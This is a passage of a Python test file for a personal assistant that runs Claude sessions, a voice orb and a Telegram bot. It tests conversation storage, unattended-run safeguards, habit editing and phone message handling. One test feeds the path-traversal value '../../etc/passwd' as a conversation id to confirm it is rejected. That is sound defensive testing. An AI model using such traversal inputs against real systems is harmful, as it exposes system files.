                  again == 0 and before == {c["id"]: len(S.transcript(c["id"]))
                                            for c in S._load()["convos"]})
            # What the page sends is checked against sessions.json.
            post = serve._route(serve._POST_ROUTES, "/api/queue")
            got = []
            fake = types.SimpleNamespace(_json=lambda o, code=200: got.append(o))
            for cv in ("../../etc/passwd", "20991231-000000-nobody", {"x": 1}, X):
                post(fake, {"text": "Check " + str(cv)[:8], "convo": cv})
            made = [open(os.path.join(QD, r["file"]), encoding="utf-8").read()
                    for r in got]
            check("queue: a bogus or path-like convo is dropped",
                  not any("convo:" in m for m in made[:3])
                  and [r.get("lands") for r in got] == ["day", "day", "day", "convo"]
                  and f"convo: {X}\n" in made[3] and all("land: yes" in m for m in made))
            # The orb: an answered question lands in Said out loud.
            VOICE.respond = lambda text, *a, **k: {
                "heard": text, "text": "Lunch at one.", "say": "Lunch at one.",
                "tier": 2, "lang": "en"}
            orb = serve._route(serve._POST_ROUTES, "/api/voice/turn")
            got.clear()
            orb(fake, {"text": "When is lunch?", "speak": False})
            vc = got[0].get("convo", "")
            vt = S.transcript(vc) if vc else []
            vtopic = next((c["topic"] for c in S._load()["convos"] if c["id"] == vc), "")
            check("orb: an answered question lands in Said out loud and returns it",
                  vtopic.startswith("Said out loud · ")
                  and [(e["k"], e["t"]) for e in vt]
                  == [("her", "When is lunch?"), ("claude", "Lunch at one.")],
                  str(got)[:200])
            got.clear()
            orb(fake, {"text": "And dinner?", "speak": False})
            check("orb: the day keeps one Said out loud conversation",
                  got[0].get("convo") == vc and len(S.transcript(vc)) == 4)
            vconv = next(c for c in S._load()["convos"] if c["id"] == vc)
            check("orb: what she already heard is kept without an unread mark, "
                  "and never held for a later turn",
                  not vconv.get("unread") and not vconv.get("landed")
                  and all(e.get("via") == "voice" for e in S.transcript(vc)))
            # Telegram: Claude's answer and a free lookup, in one conversation.
            serve.agents.program = lambda: ["claude"]
            serve.RP.claude_path = lambda: "claude"
            serve.RP.args = lambda *a, **k: []
            serve.RP.drafts_watch_start = lambda *a, **k: None
            serve.RP.drafts_watch_end = lambda *a, **k: None
            subprocess.run = lambda *a, **k: types.SimpleNamespace(
                stdout="Your lease ends 3 March.", stderr="", returncode=0)
            done_ev, said = threading.Event(), []
            serve.telegram_ask("When does my lease end?",
                               lambda m, f=None: (said.append(m), done_ev.set()))
            done_ev.wait(5)
            subprocess.run = _no_run
            TG.on_answer = lambda qq, a: serve.land_exchange("telegram", qq, a)
            TG._answered("plan?", "Three things today.")
            tg = [c for c in S._load()["convos"]
                  if (c.get("daily") or "").startswith("telegram:")]
            tt = S.transcript(tg[0]["id"]) if len(tg) == 1 else []
            check("telegram: her asks and their answers land in one conversation",
                  said == ["Your lease ends 3 March."]
                  and [(e["k"], e["t"]) for e in tt]
                  == [("her", "When does my lease end?"),
                      ("claude", "Your lease ends 3 March."),
                      ("her", "plan?"), ("claude", "Three things today.")]
                  and tg[0]["topic"].startswith("On Telegram · "), str(tt)[:200])
            # A forwarded line in Telegram is never read as her correction.
            import corrections as CORR
            serve.land_exchange("telegram", "No, that's wrong, it is Tuesday",
                                "Noted.")
            tfile = os.path.join(S.TRANSCRIPTS, tg[0]["id"] + ".json")
            check("telegram: a landed line is never counted as her correction, "
                  "and the conversation holds nothing for a model",
                  os.path.isfile(tfile) and CORR.read_page_session(tfile) is None
                  and not S._find(S._load(), tg[0]["id"]).get("landed")
                  and not S._find(S._load(), tg[0]["id"]).get("unread"),
                  str(CORR.read_page_session(tfile))[:200])
            # A fork never carries a landed answer into a conversation with hands.
            S._check_path, _cp = (lambda p: None), S._check_path
            try:
                fk = S.fork(tg[0]["id"])
            finally:
                S._check_path = _cp
            check("fork: a landed answer is never the new conversation's opening",
                  "Noted." not in (fk.get("pack") or "")
                  and "Three things today." not in (fk.get("pack") or ""),
                  str(fk.get("pack"))[:200])
            two = [S.new_convo("The brain", td, "", topic="Same second", claim=False)["id"]
                   for _ in range(3)]
            check("sessions: conversations opened in one second get their own ids",
                  len(set(two)) == 3, str(two))
        finally:
            (S.STORE, S.TRANSCRIPTS, S.LIVE_DIR, serve.QUEUE, serve.BRAIN,
             subprocess.Popen, subprocess.run, serve.rebuild, ACT.note,
             ACT.start, ACT.finish, VOICE.respond, serve.agents.program,
             serve.RP.args, serve.RP.claude_path, serve.RP.drafts_watch_start,
             serve.RP.drafts_watch_end, TG.on_answer) = saved


def _phone_turn_checks(serve):
    """A filing turn started from her phone runs with the night shift's
    fences (17 Dec review): the profile and the send refusal are read off
    the command sessions.say builds, a first turn and a resumed one, and
    one queued behind a busy turn. Nothing is started: Popen is a stub that
    stops the call. Also the worker's two duplicate guards."""
    import threading
    import time
    import agents as _AG
    import phone as P
    import run_policy as _RP
    import sessions as S

    class _Probe(BaseException):
        pass

    profiles = []

    def args(profile, cwd=None, system=""):
        profiles.append(profile)
        return []

    def popen(cmd, **kw):
        raise _Probe(kw.get("env") or {})
    saved = (S.STORE, S.TRANSCRIPTS, S.LIVE_DIR, S._which_claude,
             S.edited_since_written, _RP.args, _AG.provider, S.subprocess.Popen,
             S._keep_awake)
    cid = "20261217-120000-said"
    with tempfile.TemporaryDirectory() as td:
        try:
            S.STORE = os.path.join(td, "sessions.json")
            S.TRANSCRIPTS = os.path.join(td, "sessions")
            S.LIVE_DIR = os.path.join(S.TRANSCRIPTS, "live")
            os.makedirs(S.LIVE_DIR)
            S._which_claude = lambda: "claude"
            S.edited_since_written = lambda convo: []
            S._keep_awake = lambda pid: None
            _RP.args = args
            _AG.provider = lambda: "claude"
            S.subprocess.Popen = popen

            def turn(sid, unattended):
                S._save({"convos": [{"id": cid, "src": "Said out loud",
                                     "path": S.ROOT, "topic": "Said out loud",
                                     "files": {}, "named": True, "sid": sid}],
                         "hands": {S.ROOT: cid}})
                del profiles[:]
                try:
                    S.say(cid, "I called a friend", unattended=unattended)
                except _Probe as p:
                    return profiles[-1:], p.args[0]
                return profiles[-1:], {}
            got = {k: turn(sid, u) for k, sid, u in (
                ("phone", None, True), ("phone-resumed", "abc", True),
                ("orb", "abc", False))}
            check("phone: a filing turn from her phone gets the night shift's fences",
                  got["phone"][0] == ["scheduled"]
                  and got["phone"][1].get("LIFEBRAIN_UNATTENDED") == "1"
                  and got["phone-resumed"][0] == ["scheduled"]
                  and got["phone-resumed"][1].get("LIFEBRAIN_UNATTENDED") == "1",
                  str({k: (v[0], v[1].get("LIFEBRAIN_UNATTENDED")) for k, v in got.items()}))
            check("phone: the talk orb's turn in the same conversation stays attended",
                  got["orb"][0] == ["attended"]
                  and "LIFEBRAIN_UNATTENDED" not in got["orb"][1], str(got["orb"][0]))
            # Queued behind a busy turn: the flag rides with it.
            S._live[cid] = {"proc": None}
            try:
                S.say(cid, "and I paid the plumber", unattended=True)
                S.say(cid, "from the orb")
                box = next(c for c in S._load()["convos"] if c["id"] == cid)["outbox"]
            finally:
                S._live.pop(cid, None)
            check("phone: a phone turn queued behind a busy one keeps its fences",
                  [b.get("unattended") for b in box] == [True, False], str(box))
            # serve's route: Telegram (typed or a voice note) is unattended,
            # the page's orb is not.
            calls = []
            saved_sv = (serve.SESS.say, serve.SESS._load, serve.day_convo)
            serve.SESS.say = lambda *a, **k: calls.append(k.get("unattended"))
            serve.SESS._load = lambda: {"hands": {S.ROOT: cid}, "convos": []}
            serve.day_convo = lambda kind: {"id": cid, "path": S.ROOT}
            try:
                serve.voice_file_update("x", via="telegram")
                serve.voice_file_update("x", "dump", via="telegram")
                serve.voice_file_update("x")
            finally:
                serve.SESS.say, serve.SESS._load, serve.day_convo = saved_sv
            check("phone: voice_file_update passes the fences for Telegram only",
                  calls == [True, True, False], str(calls))
            src = open(os.path.join(HERE, "serve.py"), encoding="utf-8").read()
            vn = src[src.index("def _voice_note_asks"):]
            vn = vn[:vn.index("\ndef ")]
            check("phone: a Telegram voice note's filing turn is marked telegram",
                  "voice_file_update(q, via=\"telegram\")" in vn
                  and "voice_file_update(q, \"dump\", via=\"telegram\")" in vn
                  and "voice_file_update(q)" not in vn)
        finally:
            (S.STORE, S.TRANSCRIPTS, S.LIVE_DIR, S._which_claude,
             S.edited_since_written, _RP.args, _AG.provider, S.subprocess.Popen,
             S._keep_awake) = saved

    # m6 (a): a ladder call that timed out cannot file through its own jot,
    # and one whose jot already filed is reported as filed, not filed again.
    saved_to = P.MODEL_TIMEOUT
    P.MODEL_TIMEOUT = 0.1
    try:
        go, filed = threading.Event(), []

        def slow(text, history=""):
            go.wait(2)
            if P.jot_ok():
                filed.append(text)
            return {"text": "Filed in the inbox: x"}
        late = P._with_timeout(slow, "pick up milk", "")
        go.set()
        time.sleep(0.2)

        def quick_jot(text, history=""):
            P.jot_ok()
            time.sleep(1)
            return {"text": "Filed in the inbox: x"}
        early = P._with_timeout(quick_jot, "x", "")
    finally:
        P.MODEL_TIMEOUT = saved_to
    check("phone: a timed-out ladder call never files the message a second time",
          late is None and filed == [] and P.jot_ok()
          and (early or {}).get("text", "").startswith("Filed in the inbox"),
          f"{late} {filed} {early}")

    # m6 (b): the inflight entry goes the moment the filing turn is set going.
    saved_p = (P.STATE, P.LOG, P._typing, P._capture_only, P.snapshot)
    saved_hooks = dict(P.HOOKS)
    with tempfile.TemporaryDirectory() as td:
        try:
            P.STATE = os.path.join(td, ".phone.json")
            P.LOG = os.path.join(td, "log.jsonl")
            P._typing = lambda tok, chat: threading.Event()
            P._capture_only = lambda: False
            P.snapshot = lambda: {}
            seen = []

            def file_update(text, via=""):
                return {"id": "c1"}
            P.HOOKS.clear()
            P.HOOKS["file_update"] = file_update
            import telegram_bridge as TG
            saved_send = TG._send

            def send(token, chat, text, **kw):
                seen.append(list(P._load().get("inflight") or []))
                return True
            TG._send = send
            try:
                P._inflight_add("m1", "had lunch with a friend")
                P.handle_text("T", 1, "had lunch with a friend",
                              lambda t, h="": {"update": "x"}, lambda t: None,
                              lambda: None, mid="m1")
            finally:
                TG._send = saved_send
            check("phone: a filing turn set going leaves the inflight list before the reply",
                  seen == [[]], str(seen))
        finally:
            (P.STATE, P.LOG, P._typing, P._capture_only, P.snapshot) = saved_p
            P.HOOKS.clear()
            P.HOOKS.update(saved_hooks)
            P._watch.clear()
            P._snaps.clear()


def _habit_edit_checks(serve):
    """Add and retire a habit on the page (Batch C3). Scratch folder only:
    serve.BRAIN points at it, nothing rebuilds."""
    import model as _M
    saved = serve.BRAIN
    seed = ("---\nupdated: 2026-01-01\n---\n\n# Habits\n\nNotes.\n\n"
            "## Floss\n\n- **Target:** 3\n- **Group:** Evening\n"
            "- **Log:** 2026-10-05, 2026-08-29\n\n"
            "## Stretch\n\n- **Target:** 2\n- **Log:** 2026-11-01\n")
    with tempfile.TemporaryDirectory() as td:
        try:
            serve.BRAIN = td
            hp = os.path.join(td, "habits.md")
            rp = os.path.join(td, "habits-retired.md")
            with open(hp, "w", encoding="utf-8") as f:
                f.write(seed)
            serve.add_habit("Read  a page", "4")
            names = [h["name"] for h in _M.load_habits(hp)]
            check("habit add: the new habit loads with its target",
                  names == ["Floss", "Stretch", "Read a page"]
                  and _M.load_habits(hp)[2]["target"] == 4
                  and _M.load_habits(hp)[2]["group"] == "Day")
            for bad, why in (("floss", "same name, other case"),
                             ("Floss", "same name"), ("", "no name")):
                try:
                    serve.add_habit(bad, 3)
                    check(f"habit add refuses {why}", False)
                except ValueError:
                    check(f"habit add refuses {why}", True)
            for bad in ("0", "8", "x", None):
                try:
                    serve.add_habit("Walk", bad)
                    check(f"habit add refuses target {bad!r}", False)
                except ValueError:
                    check(f"habit add refuses target {bad!r}", True)
            before = open(hp, encoding="utf-8").read()
            serve.retire_habit("floss")
            after = open(hp, encoding="utf-8").read()
            kept = open(rp, encoding="utf-8").read()
            check("habit retire: gone from habits.md, others untouched",
                  "Floss" not in after and "## Stretch" in after
                  and "- **Log:** 2026-11-01" in after
                  and [h["name"] for h in _M.load_habits(hp)]
                  == ["Stretch", "Read a page"])
            check("habit retire: the Log line moves byte for byte",
                  "- **Log:** 2026-10-05, 2026-08-29\n" in kept
                  and "- **Retired:** " in kept and "## Floss" in kept
                  and "- **Log:** 2026-10-05, 2026-08-29" in before)
            try:
                serve.retire_habit("Floss")
                check("habit retire: a habit already gone is refused", False)
            except ValueError:
                check("habit retire: a habit already gone is refused", True)
            try:
                serve.add_habit("floss", 3)
                check("habit add: a retired name is refused", False)
            except ValueError:
                check("habit add: a retired name is refused", True)
            serve.retire_habit("Stretch")
            check("habit retire: a second one is appended to the file",
                  open(rp, encoding="utf-8").read().count("## ") == 2)
        finally:
            serve.BRAIN = saved


def _phone_checks(serve):
    """Her bot as one thread (17 Dec, phone.py): typed text understood,
    reports back, receipts, quiet hours, the cap, the catch-up line, and the
    review's fixes (a phone run's fences, never losing a message, single-use
    buttons, the worker). The bridge's own loop is driven by a FAKE Telegram
    (scripted getUpdates in, sendMessage captured out); the model, the runs
    and the clock pushes are stubs and every state file is in a temp folder.
    No network, no model, no run, and her bot's key file is never read."""
    import threading
    import time
    from datetime import datetime as _dt
    import agents as _AG
    import answers as _AN
    import phone as P
    import sentinel as _SEN
    import telegram_bridge as TG

    class _Stop(BaseException):
        pass

    class _Probe(BaseException):
        pass

    pushes = ("_morning_push", "_news_push", "_evening_push", "_update_reminder",
              "_school_push", "_routine_push", "_moment_push")
    tg_names = pushes + ("_api", "_load", "_save", "_capture_only",
                         "_mechanical", "_find_files", "on_answer")
    saved_tg = {n: getattr(TG, n) for n in tg_names}
    saved_p = {n: getattr(P, n) for n in ("STATE", "LOG", "QUEUE", "BRAIN",
                                          "CONFIG", "_now", "_typing",
                                          "_model_busy", "MODEL_TIMEOUT")}
    saved_hooks = dict(P.HOOKS)
    saved_sv = (serve.QUEUE, serve.start_agent, serve._run_limit_hit)
    saved_rp_args, saved_prog = serve.RP.args, _AG.program
    saved_an = (_AN._live_ws, getattr(_AN, "source", None), _AN._people)
    CHAT = 4242
    sent, batches, captured, dumped, answered, typing = [], [], [], [], [], []
    starts, busy, capture_only, fail_on = [0], [False], [False], [None]

    def api(token, method, **kw):
        if method == "getUpdates":
            if not batches:
                raise _Stop()
            return {"ok": True, "result": batches.pop(0)}
        if method == "sendMessage":
            t = kw.get("text", "")
            if fail_on[0] and fail_on[0] in t:
                raise OSError("network blip")
            sent.append({"text": t, "markup": kw.get("reply_markup") or ""})
        return {"ok": True, "result": {}}

    uid = [100]

    def msg(text, age=0, **extra):
        uid[0] += 1
        m = {"message_id": uid[0], "date": int(time.time() - age),
             "chat": {"id": CHAT, "type": "private"}, "from": {"id": CHAT},
             "text": text}
        m.update(extra)
        return {"update_id": uid[0], "message": m}

    def tap(data):
        uid[0] += 1
        return {"update_id": uid[0], "callback_query": {
            "id": "cb%d" % uid[0], "data": data,
            "message": {"chat": {"id": CHAT}}}}

    def drive(*batch_list, text_fn=None, wait=True):
        batches[:] = list(batch_list)
        del sent[:]
        try:
            TG.run(lambda t: captured.append(t), lambda: None, None,
                   lambda t, mode="dump", files=None: dumped.append(t),
                   None, None, None, None, None, text_fn)
        except _Stop:
            pass
        if wait:
            P.drain(10)
        return list(sent)

    def ladder(res, delay=0.0, gate=None):
        calls = []

        def fn(text, history=""):
            calls.append(text)
            if gate is not None:
                gate.wait(5)
            if delay:
                time.sleep(delay)
            if isinstance(res, Exception):
                raise res
            return dict(res)
        fn.calls = calls
        return fn

    def texts(out):
        return [m["text"] for m in out]

    with tempfile.TemporaryDirectory() as td:
        try:
            brain = os.path.join(td, "brain")
            os.makedirs(os.path.join(brain, "drafts"))
            people = os.path.join(brain, "people.md")
            with open(people, "w", encoding="utf-8") as f:
                f.write("# People\n\n## A friend\n- **Last:** 2026-12-01\n")
            with open(os.path.join(brain, "today.md"), "w", encoding="utf-8") as f:
                f.write("# Today\n\n## Do these three\n- [ ] Call the bank\n")
            cfgp = os.path.join(td, "config.json")
            with open(cfgp, "w", encoding="utf-8") as f:
                json.dump({"telegram": {"quiet": "22:30-07:00"},
                           "night": {"enabled": True, "at": "01:00"},
                           "sources": ["~/somewhere"]}, f)
            P.STATE = os.path.join(td, ".phone.json")
            P.LOG = os.path.join(td, "phone-log.jsonl")
            P.QUEUE = serve.QUEUE = os.path.join(td, "queue")
            os.makedirs(P.QUEUE)
            P.BRAIN, P.CONFIG = brain, cfgp
            P._now = lambda: _dt(2026, 12, 17, 12, 0)
            P._typing = lambda tok, chat: (typing.append(chat), threading.Event())[1]
            P._model_busy = lambda: False
            for d in (P._watch, P._snaps, P._bound, P._asks, P._tapped):
                d.clear()
            P._gap.update(checked=True, said=False)
            P._poll["last"] = time.time()
            P._heard["at"] = 0.0
            TG._api = api
            TG._load = lambda: {"token": "T", "chat_id": CHAT, "menu_v": 3}
            TG._save = lambda conf: None
            TG._capture_only = lambda: capture_only[0]
            TG._mechanical = lambda q, strict=False: None
            TG._find_files = lambda q, limit=5: []
            TG.on_answer = lambda q, a: answered.append((q, a))
            for n in pushes:
                setattr(TG, n, lambda *a, **k: None)
            start_calls = []

            def fake_start(*a, **k):
                start_calls.append((a, k))
                starts[0] += 1
            serve.start_agent = fake_start
            serve._run_limit_hit = lambda *a, **k: ""
            filed_updates, update_vias = [], []

            def file_update(text, via=""):
                filed_updates.append(text)
                update_vias.append(via)
                with open(people, "w", encoding="utf-8") as f:
                    f.write("# People\n\n## A friend\n- **Last:** 2026-12-17\n")
                return {"id": "c1", "via": via}
            P.HOOKS.clear()
            P.HOOKS.update(file_update=file_update, queue=serve.phone_queue,
                           do_now=serve.phone_do_now, run_busy=lambda: busy[0],
                           start_run=serve.phone_start_run,
                           convo_busy=lambda cid: False,
                           convo_state=lambda cid, since="": {
                               "state": "done", "files": [people]})

            # 1. A run a phone tap starts gets the night shift's fences.
            _AG.program = lambda: ["claude"]

            def probe(profile, cwd=None, system=""):
                raise _Probe(profile)
            serve.RP.args = probe
            got = {}
            for by in ("telegram", "auto", "you"):
                try:
                    serve._start_agent("queue", "", by)
                except _Probe as p:
                    got[by] = p.args[0]
                except Exception as e:                  # noqa: BLE001
                    got[by] = repr(e)[:60]
            serve.RP.args, _AG.program = saved_rp_args, saved_prog
            check("phone: a run started from a phone tap gets the unattended fences",
                  got.get("telegram") == got.get("auto") == "scheduled"
                  and got.get("you") != "scheduled", str(got))

            # A note is filed, and the reply says where.
            fn = ladder({"tier": 2, "text": "Okay.", "say": "Okay."})
            out = drive([msg("pick up the parcel at the shop")], text_fn=fn)
            check("phone: a typed note goes down the ladder and is filed",
                  fn.calls and captured[-1:] == ["pick up the parcel at the shop"]
                  and texts(out) == ["Filed in your inbox ✓"]
                  and typing == [CHAT], str(out))

            # A question: the answer, then where it came from.
            n_cap = len(captured)
            fn = ladder({"tier": 2, "text": "Thursday at three.", "say": "x"})
            out = drive([msg("when is the dentist?")], text_fn=fn)
            check("phone: a question gets the answer and a source line",
                  len(out) == 1 and out[0]["text"].startswith("Thursday at three.")
                  and "From " in out[0]["text"].split("\n")[-1]
                  and answered[-1:] == [("when is the dentist?", "Thursday at three.")]
                  and len(captured) == n_cap, str(out))

            # She tells it something: set going, "filing", then a receipt.
            fn = ladder({"tier": 2, "update": "saw a friend", "say": "Adding.",
                         "filed_as": "Lunch with a friend today"})
            out = drive([msg("had lunch with a friend today")], text_fn=fn)
            P.tick("T", CHAT)
            ts = texts(out) + texts(sent[len(out):])
            check("phone: an update says it is filing, then names what changed",
                  len(ts) == 2 and ts[0].startswith("Filing it now")
                  and "Changed on your Mac: People (A friend last spoke)"
                  in ts[1] and update_vias[-1:] == ["telegram"], str(ts))
            check("phone: the filing reply promises a message once",
                  ts and ts[0].count("I'll ") == 1, str(ts[:1]))

            # A sentence that starts with an old keyword is a sentence.
            fn2 = ladder({"tier": 2, "text": "Okay.", "say": "Okay."})
            out = drive([msg("draft a note to the plumber about the tap")],
                        text_fn=fn2)
            check("phone: 'draft a note to …' is a sentence, not the drafts command",
                  len(fn2.calls) == 1
                  and not any("There are" in t or "drafts" in t.lower()
                              for t in texts(out)), str(out))
            check("phone: the drafts command still needs nothing or a number",
                  TG._is_draft_cmd("drafts") and TG._is_draft_cmd("Draft 2")
                  and TG._is_draft_cmd("draft 3 make it shorter")
                  and not TG._is_draft_cmd("draft an email to the plumber"))
            check("phone: 'send a friend a message' is not a file request",
                  not TG._is_fetch("send a friend a message saying hi from me")
                  and not TG._is_fetch("find a dentist near the flat")
                  and not TG._is_fetch("get milk")
                  and TG._is_fetch("send me my CV") and TG._is_fetch("send: lease")
                  and TG._is_fetch("find the lease")
                  and TG._is_fetch("share the pottery deck"))
            check("phone: a two-letter document name is searched as a whole word",
                  "cv" in TG.SHORT_NAMES and TG._in_name("cv", "2026 cv - acme.docx")
                  and not TG._in_name("cv", "csv-export.md")
                  and TG._in_name("lease", "flat_leases-2026.pdf")
                  and not TG._in_name("lease", "release-notes.md"))
            check("phone: only a message that wants a file searches the files",
                  TG._wants_file("give me the pottery file")
                  and TG._wants_file("can you send the lease?")
                  and TG._wants_file("where is the lease pdf?")
                  and TG._wants_file("where is the lease?")
                  and TG._wants_file("my cv please?")
                  and TG._wants_file("the boarding pass for friday?")
                  and not TG._wants_file("can you plan my week?")
                  and not TG._wants_file("draft a note to the plumber")
                  and not TG._wants_file("what did I decide about the flat?")
                  and not TG._wants_file("write the report document")
                  and not TG._wants_file("did I send the deck to a friend?")
                  and not TG._wants_file("have I paid the invoice?")
                  and not TG._wants_file("when is the lease up?")
                  and not TG._wants_file("how do I renew the certificate?"))
            # Through the bridge: a question about the deck never sends it.
            looked = []
            TG._find_files = lambda q, limit=5: (looked.append(q), [])[1]
            fn3 = ladder({"tier": 2, "text": "Okay.", "say": "Okay."})
            drive([msg("did I send the deck to a friend?")], text_fn=fn3)
            drive([msg("where is the lease?")], text_fn=fn3)
            TG._find_files = lambda q, limit=5: []
            check("phone: 'did I send the deck?' is not a file search, 'where is the lease?' is",
                  looked == ["where is the lease?"], str(looked))
            check("phone: the paid ask needs punctuation or the word alone",
                  TG._is_ask_cmd("ask: anything at all")
                  and TG._is_ask_cmd("ask, what did I decide about the flat")
                  and TG._is_ask_cmd("ask - the plan for tomorrow?")
                  and TG._is_ask_cmd("claude: sort my week")
                  and TG._is_ask_cmd("Claude, sort my week")
                  and TG._is_ask_cmd("ask\nwhat is on friday")
                  and TG._is_ask_cmd("ask") and TG._is_ask_cmd("claude")
                  and not TG._is_ask_cmd("ask what did I decide about the flat")
                  and not TG._is_ask_cmd("claude sort my week")
                  and not TG._is_ask_cmd("ask the plumber about the tap")
                  and not TG._is_ask_cmd("asked the plumber"))
            # m8: a make-it sentence skips the free lookup; "plan" alone does not.
            mech = []

            def fake_mech(q, strict=False):
                mech.append(q)
                return "Today's three."
            TG._mechanical = fake_mech
            fn4 = ladder({"tier": 2, "text": "Okay.", "say": "Okay."})
            o_tom = drive([msg("plan tomorrow")], text_fn=fn4)
            n_mech = len(mech)
            drive([msg("plan a dinner for six on friday")], text_fn=fn4)
            TG._mechanical = lambda q, strict=False: None
            # A bare "plan" is the bridge's own command before this point,
            # which reads her real plan, so it is checked on the gate alone.
            check("phone: a make-it sentence goes to the ladder, 'plan' is still answered",
                  not TG._skips_lookup("plan") and not TG._skips_lookup("plan tomorrow")
                  and TG._skips_lookup("plan a dinner for six on friday")
                  and (texts(o_tom) or [""])[0].startswith("Today's three.")
                  and len(mech) == n_mech
                  and fn4.calls == ["plan a dinner for six on friday"],
                  f"{len(o_tom)} {len(mech)} {n_mech} {len(fn4.calls)}")

            # 2. The "filing" reply fails to send: the filing still happened,
            # once, and nothing is filed twice.
            n_cap, n_up = len(captured), len(filed_updates)
            fail_on[0] = "Filing it now"
            out = drive([msg("had coffee with a friend")], text_fn=fn)
            fail_on[0] = None
            P._watch.clear()
            check("phone: a failed send never loses an update (it is set going first)",
                  len(filed_updates) == n_up + 1 and len(captured) == n_cap
                  and not P.waiting() and not (P._load().get("inflight")),
                  f"{texts(out)} {filed_updates[n_up:]} {captured[n_cap:]}")
            n_cap = len(captured)
            fail_on[0] = "Thursday"
            fn = ladder({"tier": 2, "text": "Thursday at three."})
            out = drive([msg("when is the dentist again?")], text_fn=fn)
            fail_on[0] = None
            check("phone: an answer that fails to send is filed instead",
                  captured[n_cap:] == ["when is the dentist again?"], str(texts(out)))

            # 3 and 5. A request for the full brain: filed, shown how it was
            # read, three buttons, nothing started.
            n_cap = len(captured)
            fn = ladder({"tier": 3, "full": "Draft a note to the landlord about the heating."})
            ask = "can you draft a note to the landlord about the heating?"
            out = drive([msg(ask)], text_fn=fn)
            mk = out[0]["markup"] if out else ""
            check("phone: a full-brain ask is filed, offers three buttons, starts nothing",
                  len(out) == 1 and all(b in mk for b in ("Look it up", "Do it now",
                                                          "Tonight"))
                  and "I read it as: “Draft a note to the landlord" in out[0]["text"]
                  and starts[0] == 0 and not os.listdir(P.QUEUE)
                  and captured[n_cap:] == [ask], str(out))
            go = re.search(r'"g:([0-9a-f]+)"', mk)
            key = go.group(1) if go else "none"
            check("phone: Look it up asks her own words, not the model's reading",
                  TG._pending.get(key) == ask, str(TG._pending.get(key))[:80])

            # The small model has nothing: the way on is offered, and a
            # money question is told where money lives instead.
            fnb = ladder({"tier": 2, "text": "The brain's notes don't hold that.",
                          "say": "The brain's notes don't hold that."})
            askb = "what did I decide about the flat in the spring?"
            out = drive([msg(askb)], text_fn=fnb)
            mkb = out[0]["markup"] if out else ""
            kb = re.search(r'"a:([0-9a-f]+)"', mkb)
            check("phone: 'not in my notes' offers Look it up, in her words",
                  len(out) == 1 and "Look it up" in mkb and "Do it now" not in mkb
                  and out[0]["text"].startswith("The brain's notes don't hold that.")
                  and kb and TG._pending.get(kb.group(1)) == askb, str(out))
            fno = ladder({"tier": 2, "text": "Okay.", "say": "Okay."})
            asko = "send a friend a message saying hi from me"
            n_cap = len(captured)
            out = drive([msg(asko)], text_fn=fno)
            mko = out[0]["markup"] if out else ""
            check("phone: a message for someone else is filed and offered as a draft to make",
                  len(out) == 1 and "Do it now" in mko and "Tonight" in mko
                  and captured[n_cap:] == [asko] and starts[0] == 0
                  and not P.OUTWARD_RX.match("email is down again")
                  and not P.OUTWARD_RX.match("message from the landlord: fixed")
                  and not P.OUTWARD_RX.match("send me the lease"), str(out))
            check("phone: 'I don't have access to that' is the same dead end",
                  P.BLANK_RX.search("I don't have access to your repo or git history.")
                  and P.BLANK_RX.search("I can't check that from here.")
                  and P.BLANK_RX.search("I can't search the web or run commands.")
                  and not P.BLANK_RX.search("You have three tasks today, and "
                                            "the launch is blocked by review."))
            out = drive([msg("how much is in my bank account?")], text_fn=fnb)
            check("phone: a money question gets no button and is sent to the page",
                  len(out) == 1 and not out[0]["markup"]
                  and "Money stays off the phone" in out[0]["text"], str(out))

            # 10. Another ask is already waiting: the reply counts it.
            with open(os.path.join(P.QUEUE, "2026-12-17-090000-older.md"), "w",
                      encoding="utf-8") as f:
                f.write("---\ntitle: older\nstatus: pending\n---\n\nolder ask\n")

            # 4. "Do it now", tapped twice: one item, one run.
            busy[0] = True
            out = drive([tap("g:" + key)], [tap("g:" + key)])
            qs = sorted(q for q in os.listdir(P.QUEUE) if "older" not in q)
            body = open(os.path.join(P.QUEUE, qs[0]), encoding="utf-8").read() if qs else ""
            _, _, rest = body.partition("\n---\n")
            check("phone: Do it now queues her words with via: telegram and starts one run",
                  len(qs) == 1 and "via: telegram" in body and "land: yes" in body
                  and rest.strip().startswith(ask)
                  and "A hint, not her words" in rest and "brain/" not in rest
                  and starts[0] == 1 and start_calls[-1][1].get("by") == "telegram",
                  f"{qs} {starts} {rest[:120]!r} {start_calls[-1:]}")
            # m5: a phone ask with a model-written hint counts as quoting
            # others, so a page run that works it gets copy-only drafts.
            saved_qd = serve.RP.QUEUE_DIR
            serve.RP.QUEUE_DIR = P.QUEUE
            try:
                quotes = serve.RP._queue_quotes_others()
            finally:
                serve.RP.QUEUE_DIR = saved_qd
            check("phone: a queued phone ask with the model's hint counts as others' words",
                  quotes and P.READING == 240
                  and len(P.queue_text("x", "y " * 400).split("read this as “")[1]
                          .split("”")[0]) <= P.READING)
            ts = texts(out)
            check("phone: a second tap on Do it now starts nothing more, and says so",
                  len(ts) == 2 and ts[0].startswith("Started")
                  and "the 1 other ask waiting" in ts[0]
                  and ts[1].startswith("Already started"), str(ts))
            os.remove(os.path.join(P.QUEUE, "2026-12-17-090000-older.md"))

            # The run finishes: reported once, never again, not after a restart.
            busy[0] = False
            if qs:
                path = os.path.join(P.QUEUE, qs[0])
                with open(path, "w", encoding="utf-8") as f:
                    f.write(body.replace("status: pending", "status: done")
                            + "\n## Outcome\n\nThe note is drafted for you.\n")
                old = time.time() - 600
                os.utime(path, (old, old))
            other = os.path.join(P.QUEUE, "2026-12-17-120000-from-the-page.md")
            with open(other, "w", encoding="utf-8") as f:
                f.write("---\ntitle: from the page\nstatus: done\n---\n\nx\n"
                        "\n## Outcome\n\nDone.\n")
            os.utime(other, (time.time() - 600,) * 2)
            first = drive([])
            again = drive([])
            P._snaps.clear()
            P._watch.clear()
            P._bound.clear()
            after_restart = drive([])
            check("phone: a finished phone ask is reported once, with its outcome",
                  len(first) == 1 and "The note is drafted for you." in first[0]["text"]
                  and first[0]["text"].startswith("Done: “" + ask[:40])
                  and P.UNKNOWN in first[0]["text"]
                  and not again and not after_restart, str(first + again + after_restart))

            # 3. After a restart the buttons are gone: a tap says so plainly.
            out = drive([tap("z:feedbeef")])
            check("phone: a Do it now or Tonight tap after a restart says send it again",
                  texts(out) == [P.AGED_TAP] and "—" not in P.AGED_TAP
                  and "send it again" in P.AGED_TAP, str(texts(out)))

            # 4. Her daily run limit holds for a tap too.
            fn = ladder({"tier": 3, "full": "Plan the spring trip."})
            out = drive([msg("can you plan the spring trip?")], text_fn=fn)
